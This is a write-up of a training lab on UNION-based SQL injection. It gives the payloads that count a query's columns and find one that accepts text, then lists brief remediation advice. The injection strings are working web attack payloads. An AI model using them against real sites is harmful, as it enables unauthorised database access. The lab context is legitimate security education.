# Lab: SQL Injection UNION Attack, Finding a Column Containing Text

**Category:** SQL Injection
**Difficulty:** Practitioner
**Lab link:** [SQL injection UNION attack, finding a column containing text](https://portswigger.net/web-security/sql-injection/union-attacks/lab-find-column-containing-text)

## Overview

After determining the number of columns, the next step is finding which columns accept string data. The lab provides a random value that must be injected into a text-compatible column to solve it.

## Key Concepts

- **Type compatibility:** A UNION SELECT column must have a data type compatible with the corresponding column in the original query. Injecting a string into a numeric column causes an error.
- **NULL substitution:** Replace each NULL with `'a'` one at a time — when the string value appears in the response, that column accepts text.

## Attack Flow

### Step 1 — Determine number of columns

3 columns (from previous lab technique):
```
' UNION SELECT NULL,NULL,NULL--
```

### Step 2 — Find the text column

Test each position with a string:
```
' UNION SELECT 'a',NULL,NULL--   ← error or missing value
' UNION SELECT NULL,'a',NULL--   ← 'a' appears in response = column 2 accepts text
' UNION SELECT NULL,NULL,'a'--
```

### Step 3 — Inject the lab-provided value

The lab provides a specific string (e.g. `7a8HmF`). Inject it into the text column:
```
' UNION SELECT NULL,'7a8HmF',NULL--
```

The value appears in the response — lab solved.

## Remediation

- Use parameterised queries.
- Restrict error verbosity in production responses.
